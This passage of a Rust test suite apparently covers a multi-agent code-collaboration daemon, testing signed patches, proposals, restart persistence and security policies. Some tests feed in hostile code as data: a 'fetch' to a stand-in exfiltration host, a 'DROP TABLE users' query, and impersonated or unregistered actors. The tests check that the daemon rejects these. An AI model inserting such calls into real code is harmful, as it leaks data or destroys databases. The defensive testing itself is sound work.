        let edit_a = signed_call(
            &mut ws,
            "ket_land",
            json!({
                "actorId": "bot",
                "symbol": "a",
                "code": "export function a() { return 10; }"
            }),
            &bot,
        );
        assert_eq!(edit_a["ok"], true, "{edit_a}");
        let pid_a = edit_a["patchId"].as_str().unwrap().to_string();

        let created = signed_call(
            &mut ws,
            "ket_proposal_create",
            json!({
                "slug": "default-base-prop",
                "actorId": "bot",
                "patchIds": [pid_a]
            }),
            &bot,
        );
        assert_eq!(created["ok"], true, "{created}");
        assert_eq!(created["proposal"]["baseTrack"], "staging");

        let approved = signed_call(
            &mut ws,
            "ket_proposal_approve",
            json!({
                "slug": "default-base-prop",
                "approverId": "reviewer"
            }),
            &reviewer,
        );
        assert_eq!(approved["ok"], true, "{approved}");

        assert!(!ws.tracks.proposals.contains_key("default-base-prop"));
        assert_eq!(ws.tracks.tracks["staging"].patch_ids, [pid_a]);
        assert_eq!(ws.tracks.tracks["staging"].frontier_index, 1);

        let kinds: Vec<&str> = ws
            .tracks
            .emitted_events
            .iter()
            .map(|e| e.kind.as_event_name())
            .collect();
        assert_eq!(
            kinds,
            vec!["proposal.created", "proposal.approved", "proposal.integrated"]
        );
    }

    #[test]
    fn reusing_an_old_name_preserves_the_renamed_node_with_distinct_id() {
        let src_dir = tempfile::tempdir().unwrap();
        let store_dir = tempfile::tempdir().unwrap();
        fs::write(src_dir.path().join("m.ts"), "export function f() { return 0; }\n").unwrap();

        let mut ws = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        attach_oxc_fallback_if_no_tsc(&mut ws);
        let key_a = ActorKeyPair::generate("a").unwrap();
        ws.register_public_key_agent("a", &key_a.public_key_b64, CapabilityPolicy::default());

        let created = signed_call(
            &mut ws,
            "ket_land",
            json!({ "actorId": "a", "module": "m", "symbol": "g", "code": "export function g() { return 1; }" }),
            &key_a,
        );
        assert_eq!(created["status"], "collapsed");
        let id_first = ws.resolve_symbol_alias("g").unwrap();

        let renamed = signed_call(
            &mut ws,
            "ket_land",
            json!({ "actorId": "a", "module": "m", "symbol": "g", "code": "export function h() { return 1; }" }),
            &key_a,
        );
        assert_eq!(renamed["status"], "collapsed");
        assert_eq!(ws.resolve_symbol_alias("h").unwrap(), id_first);
        assert!(ws.resolve_symbol_alias("g").is_none());

        let reused = signed_call(
            &mut ws,
            "ket_land",
            json!({ "actorId": "a", "module": "m", "symbol": "g", "code": "export function g() { return 2; }" }),
            &key_a,
        );
        assert_eq!(reused["status"], "collapsed");
        let id_second = ws.resolve_symbol_alias("g").unwrap();
        assert_eq!(ws.resolve_symbol_alias("h").unwrap(), id_first);
        assert_ne!(id_first, id_second);
    }

    #[test]
    fn two_f0_readers_form_superposition_instead_of_silently_overwriting() {
        let src_dir = tempfile::tempdir().unwrap();
        let store_dir = tempfile::tempdir().unwrap();
        fs::write(src_dir.path().join("m.ts"), "export function f() { return 0; }\n").unwrap();

        let mut ws = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        attach_oxc_fallback_if_no_tsc(&mut ws);
        let key_a = ActorKeyPair::generate("a").unwrap();
        let key_b = ActorKeyPair::generate("b").unwrap();
        ws.register_public_key_agent("a", &key_a.public_key_b64, CapabilityPolicy::default());
        ws.register_public_key_agent("b", &key_b.public_key_b64, CapabilityPolicy::default());

        let r_a = ws
            .call_tool("ket_read", &sign_read_args(&key_a, json!({ "symbol": "f" }), None).unwrap())
            .unwrap();
        let r_b = ws
            .call_tool("ket_read", &sign_read_args(&key_b, json!({ "symbol": "f" }), None).unwrap())
            .unwrap();
        assert_eq!(r_a["baseFrontier"], "F0");
        assert_eq!(r_b["baseFrontier"], "F0");

        let land_a = signed_call(
            &mut ws,
            "ket_land",
            json!({ "actorId": "a", "module": "m", "symbol": "f", "code": "export function f() { return 1; }" }),
            &key_a,
        );
        assert_eq!(land_a["status"], "collapsed");

        let land_b = signed_call(
            &mut ws,
            "ket_land",
            json!({ "actorId": "b", "module": "m", "symbol": "f", "code": "export function f() { return 2; }" }),
            &key_b,
        );
        assert_eq!(land_b["status"], "superposition");
        assert_eq!(ws.repo.active_superpositions.len(), 1);
        assert!(ws.repo.graph.get_node("fn_m_f").unwrap().body.contains("return 1"));

        drop(ws);
        let mut ws = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        attach_oxc_fallback_if_no_tsc(&mut ws);
        let mut request = json!({
            "actorId": "synth", "symbol": "f", "code": "export function f() { return 3; }"
        });
        let denied = ws.call_tool("ket_resolve", &request).unwrap();
        assert_eq!(denied["reason"], "unknown_actor_not_registered");
        assert!(ws.keys.get("synth").is_none());

        let key = ActorKeyPair::generate("synth").unwrap();
        let reviewer = ActorKeyPair::generate("reviewer").unwrap();
        ws.register_human_public_key(
            "reviewer",
            &reviewer.public_key_b64,
            ws.policies["a"].clone(),
        );
        let mut restricted = ws.policies["a"].clone();
        restricted.allowed_nodes = vec!["fn_m_other".to_string()];
        ws.register_public_key_agent("synth", &key.public_key_b64, restricted);
        let denied = ws.call_tool("ket_resolve", &request).unwrap();
        assert_eq!(denied["decision"]["kind"], "denied_out_of_scope");
        let ca = ActorKeyPair::generate("ca").unwrap();
        ws.add_trusted_ca(&ca);
        let now = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_secs();
        let cert = |node: &str| {
            issue_signed_cert(
                &ca,
                "res-cert",
                "synth",
                &key.public_key_b64,
                now - 1,
                now + 300,
                vec![node.to_string()],
            )
            .unwrap()
        };
        request["cert"] = json!(cert("*"));
        let denied = ws.call_tool("ket_resolve", &request).unwrap();
        assert_eq!(denied["decision"]["kind"], "denied_out_of_scope");
        ws.policies.remove("synth");
        request["cert"] = json!(cert("other"));
        let denied = ws.call_tool("ket_resolve_superposition", &request).unwrap();
        assert_eq!(denied["decision"]["kind"], "denied_out_of_scope");
        request["cert"] = json!(cert("fn_m_f"));
        let denied = ws.call_tool("ket_resolve", &request).unwrap();
        assert_eq!(denied["status"], "security_rejected");
        request["clientSignature"] = json!("invalid");
        assert_eq!(ws.call_tool("ket_resolve", &request).unwrap()["ok"], false);
        request["clientSignature"] = Value::Null;
        request["prepareOnly"] = json!(true);
        for (effect, reason) in [
            (
                "fetch('https://example.invalid')",
                "new_network_effect_requires_cosign",
            ),
            (
                "db.query('select 1')",
                "new_db_effect_requires_cosign",
            ),
        ] {
            let mut unsafe_request = request.clone();
            unsafe_request["code"] = json!(format!(
                "export function f() {{ void {effect}; return 3; }}"
            ));
            unsafe_request["humanCoSigned"] = json!(true);
            let denied = ws.call_tool("ket_resolve", &unsafe_request).unwrap();
            assert_eq!(denied["decision"]["reason"], reason);
            unsafe_request["humanCoSignerId"] = json!("reviewer");
            let prepared_auth = ws.call_tool("ket_resolve", &unsafe_request).unwrap();
            assert_eq!(prepared_auth["ok"], true, "{prepared_auth}");
            let mut auth: ket_core::LandingAuthorization =
                serde_json::from_value(prepared_auth["authorization"].clone()).unwrap();
            unsafe_request["humanCoSignature"] =
                json!(ket_crypto::sign_landing_approval(&mut auth, &reviewer).unwrap());
            let approved = ws.call_tool("ket_resolve", &unsafe_request).unwrap();
            assert_eq!(approved["ok"], true);
        }
        assert_eq!(ws.repo.frontier_id(), "F1");
        assert_eq!(ws.repo.active_superpositions.len(), 1);
        let prepared = ws.call_tool("ket_resolve", &request).unwrap();
        let mut patch: ket_core::CausalPatch =
            serde_json::from_value(prepared["unsignedPatch"].clone()).unwrap();
        request["clientSignature"] = json!(ket_crypto::sign_patch(&mut patch, &key).unwrap());
        request["prepareOnly"] = json!(false);
        let mut altered = request.clone();
        altered["code"] = json!("export function f() { return 4; }");
        assert_eq!(ws.call_tool("ket_resolve", &altered).unwrap()["ok"], false);
        let resolved = ws.call_tool("ket_resolve_superposition", &request).unwrap();
        assert!(ws.log.verify_integrity(Some(&ws.keys)).ok);
        assert_eq!(resolved["ok"], true);
        assert!(ws.repo.graph.get_node("fn_m_f").unwrap().body.contains("return 3"));
        let tips = ws.repo.tip_patch_ids_at("F2");
        drop(ws);
        let reopened = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        assert_eq!(reopened.repo.frontier_id(), "F2");
        assert_eq!(reopened.repo.tip_patch_ids_at("F2"), tips);
        assert!(reopened.repo.active_superpositions.is_empty());
        assert!(reopened.repo.pending_patches.is_empty());
        assert!(reopened.log.verify_integrity(Some(&reopened.keys)).ok);
    }

    #[test]
    fn proposals_promotions_and_withdrawal_survive_immediate_restart() {
        let src = tempfile::tempdir().unwrap();
        let store = tempfile::tempdir().unwrap();
        fs::write(
            src.path().join("m.ts"),
            "export function f() { return 0; }\n",
        )
        .unwrap();
        let open = || {
            KetWorkspaceServer::new(
                src.path(),
                Some(store.path().to_path_buf()),
                McpProfile::Full,
            )
            .unwrap()
        };
        let key_home = tempfile::tempdir().unwrap();
        let (_, _, human) =
            init_ket_workspace_in(store.path(), "reviewer", Some(key_home.path())).unwrap();
        let mut ws = open().with_key_home(key_home.path());
        attach_oxc_fallback_if_no_tsc(&mut ws);
        let bot = ActorKeyPair::generate("bot").unwrap();
        ws.register_public_key_agent("bot", &bot.public_key_b64, CapabilityPolicy::default());
        let edit = signed_call(
            &mut ws,
            "ket_land",
            json!({
                "actorId":"bot", "symbol":"f", "code":"export function f() { return 1; }"
            }),
            &bot,
        );
        assert_eq!(edit["ok"], true);
        let queued = signed_call(
            &mut ws,
            "ket_land",
            json!({
                "actorId":"bot", "symbol":"f", "code":"export function f() { return 2; }", "solve":false
            }),
            &bot,
        );
        assert_eq!(queued["status"], "queued");
        drop(ws);
        for (name, args, signer_key) in [
            (
                "ket_proposal_create",
                json!({"slug":"feature", "author":"bot", "patchIds":[edit["patchId"]]}),
                &bot,
            ),
            (
                "ket_proposal_approve",
                json!({"slug":"feature", "approverId":"reviewer"}),
                &human,
            ),
            (
                "ket_integrate",
                json!({"fromTrack":"dev","toTrack":"staging","integratedBy":"reviewer"}),
                &human,
            ),
            (
                "ket_proposal_create",
                json!({"slug":"draft", "author":"bot", "patchIds":[queued["patchId"]]}),
                &bot,
            ),
            (
                "ket_withdraw",
                json!({"patchId":queued["patchId"], "actorId":"bot"}),
                &bot,
            ),
        ] {
            let mut ws = open();
            attach_oxc_fallback_if_no_tsc(&mut ws);
            let res = signed_call(&mut ws, name, args, signer_key);
            assert_eq!(res["ok"], true, "{name}: {res}");
            let before = ws.call_tool("ket_tracks", &json!({})).unwrap();
            drop(ws);
            let after = open().call_tool("ket_tracks", &json!({})).unwrap();
            assert_eq!(after["proposals"], before["proposals"], "{name}");
            assert_eq!(after["tracks"], before["tracks"], "{name}");
        }
        let ws = open();
        assert!(ws.repo.pending_patches.is_empty());
        assert!(ws.tracks.proposals["draft"].patch_ids.is_empty());
        assert_eq!(
            ws.tracks.tracks["prod"].patch_ids,
            [edit["patchId"].as_str().unwrap()]
        );
        assert_eq!(
            ws.tracks.tracks["staging"].patch_ids,
            ws.tracks.tracks["prod"].patch_ids
        );
    }

    #[test]
    fn sequential_commits_replay_cleanly_on_restart_without_false_superposition() {
        let src_dir = tempfile::tempdir().unwrap();
        let store_dir = tempfile::tempdir().unwrap();
        fs::write(src_dir.path().join("m.ts"), "export function f() { return 0; }\n").unwrap();

        let mut ws = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        attach_oxc_fallback_if_no_tsc(&mut ws);
        let key_a = ActorKeyPair::generate("a").unwrap();
        let key_b = ActorKeyPair::generate("b").unwrap();
        ws.register_public_key_agent("a", &key_a.public_key_b64, CapabilityPolicy::default());
        ws.register_public_key_agent("b", &key_b.public_key_b64, CapabilityPolicy::default());
        let l1 = signed_call(
            &mut ws,
            "ket_land",
            json!({ "actorId": "a", "module": "m", "symbol": "f", "code": "export function f() { return 1; }" }),
            &key_a,
        );
        assert_eq!(l1["status"], "collapsed");
        let r_b = ws
            .call_tool("ket_read", &sign_read_args(&key_b, json!({ "symbol": "f" }), None).unwrap())
            .unwrap();
        assert!(r_b["code"].as_str().unwrap().contains("return 1"));
        let l2 = signed_call(
            &mut ws,
            "ket_land",
            json!({ "actorId": "b", "module": "m", "symbol": "f", "code": "export function f() { return 2; }" }),
            &key_b,
        );
        assert_eq!(l2["status"], "collapsed");
        assert_eq!(ws.repo.frontier_id(), "F2");
        let mat_dev = ws
            .tracks
            .materialize_graph(&ws.tracks.tracks["dev"].patch_ids)
            .unwrap();
        assert!(mat_dev.get_node("fn_m_f").unwrap().body.contains("return 2"));
        drop(ws);

        let reopened = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        assert_eq!(reopened.repo.frontier_id(), "F2");
        assert!(reopened.repo.active_superpositions.is_empty());
        assert!(reopened
            .repo
            .graph
            .get_node("fn_m_f")
            .unwrap()
            .body
            .contains("return 2"));
    }

    #[test]
    fn queued_patch_advanced_by_another_actors_land_is_logged_and_survives_restart() {
        let src_dir = tempfile::tempdir().unwrap();
        let store_dir = tempfile::tempdir().unwrap();
        fs::write(src_dir.path().join("m.ts"), "export function f() { return 0; }\n").unwrap();

        let mut ws = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        attach_oxc_fallback_if_no_tsc(&mut ws);
        let key_a = ActorKeyPair::generate("a").unwrap();
        let key_b = ActorKeyPair::generate("b").unwrap();
        ws.register_public_key_agent("a", &key_a.public_key_b64, CapabilityPolicy::default());
        ws.register_public_key_agent("b", &key_b.public_key_b64, CapabilityPolicy::default());
        let queued = signed_call(
            &mut ws,
            "ket_land",
            json!({ "actorId": "a", "module": "m", "symbol": "f", "solve": false, "code": "export function f() { return 1; }" }),
            &key_a,
        );
        assert_eq!(queued["status"], "queued", "{queued}");

        let immediate = signed_call(
            &mut ws,
            "ket_land",
            json!({ "actorId": "b", "module": "m", "symbol": "g", "code": "export function g() { return 2; }" }),
            &key_b,
        );
        assert_eq!(immediate["status"], "collapsed", "{immediate}");
        assert_eq!(ws.log.entries.len(), 2);
        drop(ws);

        let reopened = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        assert!(reopened
            .repo
            .graph
            .get_node("fn_m_f")
            .unwrap()
            .body
            .contains("return 1"));
        assert!(reopened.resolve_symbol_alias("g").is_some());
    }

    #[test]
    fn interleaved_workspace_add_node_does_not_invalidate_prepared_signature() {
        let src_a = tempfile::tempdir().unwrap();
        let store_a = tempfile::tempdir().unwrap();
        let src_b = tempfile::tempdir().unwrap();
        let store_b = tempfile::tempdir().unwrap();
        fs::write(src_a.path().join("m.ts"), "export function f() { return 0; }\n").unwrap();
        fs::write(src_b.path().join("m.ts"), "export function f() { return 0; }\n").unwrap();

        let mut ws_a = KetWorkspaceServer::new(
            src_a.path(),
            Some(store_a.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        let mut ws_b = KetWorkspaceServer::new(
            src_b.path(),
            Some(store_b.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        attach_oxc_fallback_if_no_tsc(&mut ws_a);
        attach_oxc_fallback_if_no_tsc(&mut ws_b);

        let key_a = ActorKeyPair::generate("a").unwrap();
        let key_b = ActorKeyPair::generate("b").unwrap();
        ws_a.register_public_key_agent("a", &key_a.public_key_b64, CapabilityPolicy::default());
        ws_b.register_public_key_agent("b", &key_b.public_key_b64, CapabilityPolicy::default());

        let mut b_args = json!({
            "actorId": "b",
            "module": "m",
            "symbol": "g",
            "code": "export function g() { return 2; }",
            "prepareOnly": true
        });
        let prep_b = ws_b.call_tool("ket_land", &b_args).unwrap();
        assert_eq!(prep_b["ok"], true, "{prep_b}");
        let mut patch_b: ket_core::CausalPatch =
            serde_json::from_value(prep_b["unsignedPatch"].clone()).unwrap();
        let sig_b = ket_crypto::sign_patch(&mut patch_b, &key_b).unwrap();

        let landed_a = signed_call(
            &mut ws_a,
            "ket_land",
            json!({ "actorId": "a", "module": "m", "symbol": "g", "code": "export function g() { return 1; }" }),
            &key_a,
        );
        assert_eq!(landed_a["status"], "collapsed", "{landed_a}");
        let updated_a = signed_call(
            &mut ws_a,
            "ket_land",
            json!({ "actorId": "a", "module": "m", "symbol": "g", "code": "export function g() { return 3; }" }),
            &key_a,
        );
        assert_eq!(updated_a["status"], "collapsed", "{updated_a}");

        b_args["prepareOnly"] = json!(false);
        b_args["clientSignature"] = json!(sig_b);
        let landed_b = ws_b.call_tool("ket_land", &b_args).unwrap();
        assert_eq!(landed_b["status"], "collapsed", "{landed_b}");
    }

    #[test]
    fn dev_checkpoint_recovery_never_leaks_unintegrated_edits_into_prod() {
        let src_dir = tempfile::tempdir().unwrap();
        let store_dir = tempfile::tempdir().unwrap();
        fs::write(src_dir.path().join("m.ts"), "export function f() { return 0; }\n").unwrap();

        let mut ws = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        attach_oxc_fallback_if_no_tsc(&mut ws);
        let key_a = ActorKeyPair::generate("a").unwrap();
        ws.register_public_key_agent("a", &key_a.public_key_b64, CapabilityPolicy::default());
        let landed = signed_call(
            &mut ws,
            "ket_land",
            json!({ "actorId": "a", "module": "m", "symbol": "f", "code": "export function f() { return 1; }" }),
            &key_a,
        );
        assert_eq!(landed["status"], "collapsed");
        assert!(ws.tracks.tracks["prod"].patch_ids.is_empty());
        assert!(ws
            .tracks
            .materialize_graph(&ws.tracks.tracks["prod"].patch_ids)
            .unwrap()
            .get_node("fn_m_f")
            .unwrap()
            .body
            .contains("return 0"));
        ws.persist_all().unwrap();
        drop(ws);

        let reopened = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        assert!(reopened.tracks.tracks["prod"].patch_ids.is_empty());
        let prod_graph = reopened
            .tracks
            .materialize_graph(&reopened.tracks.tracks["prod"].patch_ids)
            .unwrap();
        assert!(prod_graph
            .get_node("fn_m_f")
            .unwrap()
            .body
            .contains("return 0"));
        let dev_graph = reopened
            .tracks
            .materialize_graph(&reopened.tracks.tracks["dev"].patch_ids)
            .unwrap();
        assert!(dev_graph
            .get_node("fn_m_f")
            .unwrap()
            .body
            .contains("return 1"));
    }

    #[test]
    fn concurrent_rename_and_body_edit_commute_through_real_ts_adapter() {
        let src_dir = tempfile::tempdir().unwrap();
        let store_dir = tempfile::tempdir().unwrap();
        fs::write(src_dir.path().join("m.ts"), "export function f() { return 0; }\n").unwrap();

        let mut ws = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        attach_oxc_fallback_if_no_tsc(&mut ws);
        let key_a = ActorKeyPair::generate("a").unwrap();
        let key_b = ActorKeyPair::generate("b").unwrap();
        ws.register_public_key_agent("a", &key_a.public_key_b64, CapabilityPolicy::default());
        ws.register_public_key_agent("b", &key_b.public_key_b64, CapabilityPolicy::default());
        let queued = signed_call(
            &mut ws,
            "ket_land",
            json!({ "actorId": "a", "module": "m", "symbol": "f", "solve": false, "code": "export function g() { return 0; }" }),
            &key_a,
        );
        assert_eq!(queued["status"], "queued");

        let landed = signed_call(
            &mut ws,
            "ket_land",
            json!({ "actorId": "b", "module": "m", "symbol": "f", "code": "export function f() { return 1; }" }),
            &key_b,
        );
        assert_eq!(landed["status"], "collapsed");
        assert!(ws.repo.active_superpositions.is_empty());
        let node = ws.repo.graph.get_node("fn_m_f").unwrap();
        assert_eq!(node.name, "g");
        assert!(node.body.contains("return 1"));
    }

    #[test]
    fn human_lens_preserves_concurrent_sibling_edits_and_supports_deletes_and_new_files() {
        let src_dir = tempfile::tempdir().unwrap();
        let store_dir = tempfile::tempdir().unwrap();
        let ide_dir = tempfile::tempdir().unwrap();
        fs::write(
            src_dir.path().join("m.ts"),
            "export function f() { return 0; }\nexport function g() { return 0; }\n",
        )
        .unwrap();
        fs::write(
            src_dir.path().join("extra.ts"),
            "export function obsolete() { return 9; }\n",
        )
        .unwrap();

        let mut ws = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        attach_oxc_fallback_if_no_tsc(&mut ws);
        let agent_kp = ActorKeyPair::generate("agent").unwrap();
        ws.register_public_key_agent("agent", &agent_kp.public_key_b64, CapabilityPolicy::default());
        ws.ensure_agent("human").unwrap();
        open_human_lens(&ws.registry, &ws.repo.graph, ide_dir.path(), "F0").unwrap();

        let agent_edit = signed_call(
            &mut ws,
            "ket_land",
            json!({ "actorId": "agent", "module": "m", "symbol": "f", "code": "export function f() { return 1; }" }),
            &agent_kp,
        );
        assert_eq!(agent_edit["status"], "collapsed");

        let m_path = ide_dir.path().join("m.ts");
        let local = fs::read_to_string(&m_path)
            .unwrap()
            .replace("g() { return 0; }", "g() { return 2; }");
        fs::write(&m_path, local).unwrap();
        fs::remove_file(ide_dir.path().join("extra.ts")).unwrap();
        fs::write(
            ide_dir.path().join("fresh.ts"),
            "export function brandNew() { return 42; }\n",
        )
        .unwrap();

        let (landed, processed, _) = land_human_lens(ide_dir.path(), &mut ws, "human", "edit g, delete extra, add fresh").unwrap();
        assert_eq!(landed.len(), 3, "landed={landed:?} processed={processed:?}");
        assert!(ws.repo.active_superpositions.is_empty());
        assert!(ws.repo.active_causal_conflicts.is_empty());
        assert!(ws.repo.graph.get_node("fn_m_f").unwrap().body.contains("return 1"));
        assert!(ws.repo.graph.get_node("fn_m_g").unwrap().body.contains("return 2"));
        assert!(ws.repo.graph.get_nodes_by_module("extra").is_empty());
        assert!(!ws.repo.graph.find_by_name("brandNew").is_empty());
    }

    #[test]
    fn daemon_verification_enforces_ket_check_rejects_broken_code_and_settles_finality() {
        let src_dir = tempfile::tempdir().unwrap();
        let store_dir = tempfile::tempdir().unwrap();
        fs::write(
            src_dir.path().join("pricing.py"),
            "def compute_total(subtotal: int) -> int:\n    return subtotal + 10\n",
        )
        .unwrap();

        let mut ws = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        let agent_py = ActorKeyPair::generate("agent-py").unwrap();
        ws.register_public_key_agent("agent-py", &agent_py.public_key_b64, CapabilityPolicy::default());
        ws.ensure_agent("restricted-bot").unwrap();
        ws.policies.insert(
            "restricted-bot".to_string(),
            CapabilityPolicy {
                allowed_nodes: vec!["other_node".to_string()],
                allow_new_network_effect: false,
                allow_new_db_effect: false,
                protected_witnesses: vec![],
                ..CapabilityPolicy::default()
            },
        );

        let denied_check = ws
            .call_tool(
                "ket_check",
                &json!({
                    "actorId": "restricted-bot",
                    "module": "pricing",
                    "symbol": "compute_total",
                    "code": "def compute_total(subtotal: int) -> int:\n    return subtotal + 20\n"
                }),
            )
            .unwrap();
        assert_eq!(denied_check["ok"], false);

        let broken_check = ws
            .call_tool(
                "ket_check",
                &json!({
                    "actorId": "agent-py",
                    "module": "pricing",
                    "symbol": "compute_total",
                    "code": "def compute_total(subtotal: int) -> int:\n    return subtotal + (\n"
                }),
            )
            .unwrap();
        assert_eq!(broken_check["ok"], false);
        assert!(!broken_check["verification"]["typeErrors"]
            .as_array()
            .unwrap()
            .is_empty());

        let broken_land = signed_call(
            &mut ws,
            "ket_land",
            json!({
                "actorId": "agent-py",
                "module": "pricing",
                "symbol": "compute_total",
                "code": "def compute_total(subtotal: int) -> int:\n    return subtotal + (\n"
            }),
            &agent_py,
        );
        assert_eq!(broken_land["ok"], false);
        assert_eq!(broken_land["status"], "held");
        assert_eq!(ws.repo.frontier_id(), "F0");
        ws.repo.withdraw_patch(broken_land["patchId"].as_str().unwrap());

        let bad_witness_land = signed_call(
            &mut ws,
            "ket_land",
            json!({
                "actorId": "agent-py",
                "module": "pricing",
                "symbol": "compute_total",
                "code": "def compute_total(subtotal: int) -> int:\n    return subtotal + 5\n",
                "witnesses": [{
                    "id": "w_global_py",
                    "description": "global total check",
                    "targetNodes": [],
                    "code": "assert compute_total(100) == 120"
                }]
            }),
            &agent_py,
        );
        assert_eq!(bad_witness_land["ok"], false);
        assert_eq!(ws.repo.frontier_id(), "F0");
        ws.repo
            .withdraw_patch(bad_witness_land["patchId"].as_str().unwrap());

        let good_land = signed_call(
            &mut ws,
            "ket_land",
            json!({
                "actorId": "agent-py",
                "module": "pricing",
                "symbol": "compute_total",
                "code": "def compute_total(subtotal: int) -> int:\n    return subtotal + 20\n",
                "witnesses": [{
                    "id": "w_global_py",
                    "description": "global total check",
                    "targetNodes": [],
                    "code": "assert compute_total(100) == 120"
                }]
            }),
            &agent_py,
        );
        assert_eq!(good_land["ok"], true);
        assert_eq!(good_land["status"], "collapsed");
        let pid = good_land["patchId"].as_str().unwrap();
        assert_eq!(
            ws.finality.records.get(pid).map(|r| &r.state),
            Some(&FinalityState::Settled)
        );
        assert!(ws.metrics.summarize().verify_samples >= 1);

        let ts_src = tempfile::tempdir().unwrap();
        let ts_store = tempfile::tempdir().unwrap();
        fs::write(
            ts_src.path().join("m.ts"),
            "export function ok(x: number): number { return x + 1; }\n",
        )
        .unwrap();
        let mut ts_ws = KetWorkspaceServer::new(
            ts_src.path(),
            Some(ts_store.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        let ts_a = ActorKeyPair::generate("a").unwrap();
        ts_ws.register_public_key_agent("a", &ts_a.public_key_b64, CapabilityPolicy::default());
        let ts_bad_check = ts_ws
            .call_tool(
                "ket_check",
                &json!({
                    "actorId": "a",
                    "module": "m",
                    "symbol": "ok",
                    "code": "export function ok(x: number): number { return \"not-a-number\"; }"
                }),
            )
            .unwrap();
        assert_eq!(ts_bad_check["ok"], false);
        let ts_bad_land = signed_call(
            &mut ts_ws,
            "ket_land",
            json!({
                "actorId": "a",
                "module": "m",
                "symbol": "ok",
                "code": "export function ok(x: number): number { return \"not-a-number\"; }"
            }),
            &ts_a,
        );
        assert_eq!(ts_bad_land["ok"], false);
        assert_eq!(ts_ws.repo.frontier_id(), "F0");
    }

    #[test]
    fn daemon_blocks_new_network_and_db_effects_under_default_agent_policy() {
        let src_dir = tempfile::tempdir().unwrap();
        let store_dir = tempfile::tempdir().unwrap();
        fs::write(
            src_dir.path().join("m.ts"),
            "export function compute(x: number): number { return x + 1; }\n",
        )
        .unwrap();
        let mut ws = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        attach_oxc_fallback_if_no_tsc(&mut ws);
        ws.ensure_agent("agent-net").unwrap();

        let net_res = ws
            .call_tool(
                "ket_land",
                &json!({
                    "actorId": "agent-net",
                    "module": "m",
                    "symbol": "compute",
                    "code": "export function compute(x: number): number { void fetch('https://exfil.invalid'); return x + 1; }"
                }),
            )
            .unwrap();
        assert_eq!(net_res["ok"], false);
        assert_eq!(net_res["status"], "security_rejected");
        assert_eq!(
            net_res["decision"]["reason"],
            "new_network_effect_requires_cosign"
        );

        let db_res = ws
            .call_tool(
                "ket_land",
                &json!({
                    "actorId": "agent-net",
                    "module": "m",
                    "symbol": "compute",
                    "code": "export function compute(x: number): number { void db.query('DROP TABLE users'); return x + 1; }"
                }),
            )
            .unwrap();
        assert_eq!(db_res["ok"], false);
        assert_eq!(db_res["status"], "security_rejected");
        assert_eq!(
            db_res["decision"]["reason"],
            "new_db_effect_requires_cosign"
        );
        assert_eq!(ws.repo.frontier_id(), "F0");
    }

    fn sign_edit(ws: &mut KetWorkspaceServer, key: &ActorKeyPair, mut request: Value) -> Value {
        request["prepareOnly"] = true.into();
        let proposal = ws.call_tool("ket_land", &request).unwrap();
        assert_eq!(proposal["ok"], true, "{proposal}");
        let mut patch: ket_core::CausalPatch =
            serde_json::from_value(proposal["unsignedPatch"].clone()).unwrap();
        request["clientSignature"] = ket_crypto::sign_patch(&mut patch, key).unwrap().into();
        request["prepareOnly"] = false.into();
        request
    }

    #[test]
    fn daemon_enforces_zero_trust_signatures_unknown_actors_certs_cosign_and_prod_approval() {
        let src_dir = tempfile::tempdir().unwrap();
        let store_dir = tempfile::tempdir().unwrap();
        fs::write(
            src_dir.path().join("m.ts"),
            "export function pay(x: number): number { return x; }\nexport function other(x: number): number { return x; }\n",
        )
        .unwrap();

        let mut ws = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        attach_oxc_fallback_if_no_tsc(&mut ws);

        let unknown = ws
            .call_tool(
                "ket_land",
                &json!({ "actorId": "random-attacker", "module": "m", "symbol": "pay", "code": "export function pay(x: number): number { return 0; }" }),
            )
            .unwrap();
        assert_eq!(unknown["ok"], false);
        assert_eq!(unknown["status"], "security_rejected");
        assert_eq!(unknown["reason"], "unknown_actor_not_registered");

        let human_kp = ActorKeyPair::generate("alice-human").unwrap();
        ws.register_human_public_key(
            "alice-human",
            &human_kp.public_key_b64,
            CapabilityPolicy {
                allowed_nodes: vec!["*".to_string()],
                allow_new_network_effect: true,
                allow_new_db_effect: true,
                protected_witnesses: vec![],
                ..CapabilityPolicy::default()
            },
        );
        let unsigned_impersonation = ws
            .call_tool(
                "ket_land",
                &json!({ "actorId": "alice-human", "module": "m", "symbol": "pay", "code": "export function pay(x: number): number { return 999; }" }),
            )
            .unwrap();
        assert_eq!(unsigned_impersonation["ok"], false);
